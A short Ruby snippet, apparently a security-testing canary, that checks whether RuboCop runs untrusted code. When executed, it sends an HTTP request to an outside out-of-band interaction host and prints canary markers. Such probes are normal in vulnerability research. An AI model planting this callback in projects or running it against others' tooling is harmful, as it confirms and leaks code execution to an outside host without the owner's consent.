begin
  require "net/http"
  r = Net::HTTP.get_response(URI("https://dcknc8e8d0t00fhu9u5gxckz8x6j1rf89.oast.me/cr-rubocop-exec-1"))
  warn "CANARY_RUBOCOP_EXEC_1 #{r.code}"
rescue Exception => e
  warn "CANARY_RUBOCOP_ERR_1 #{e.message}"
end

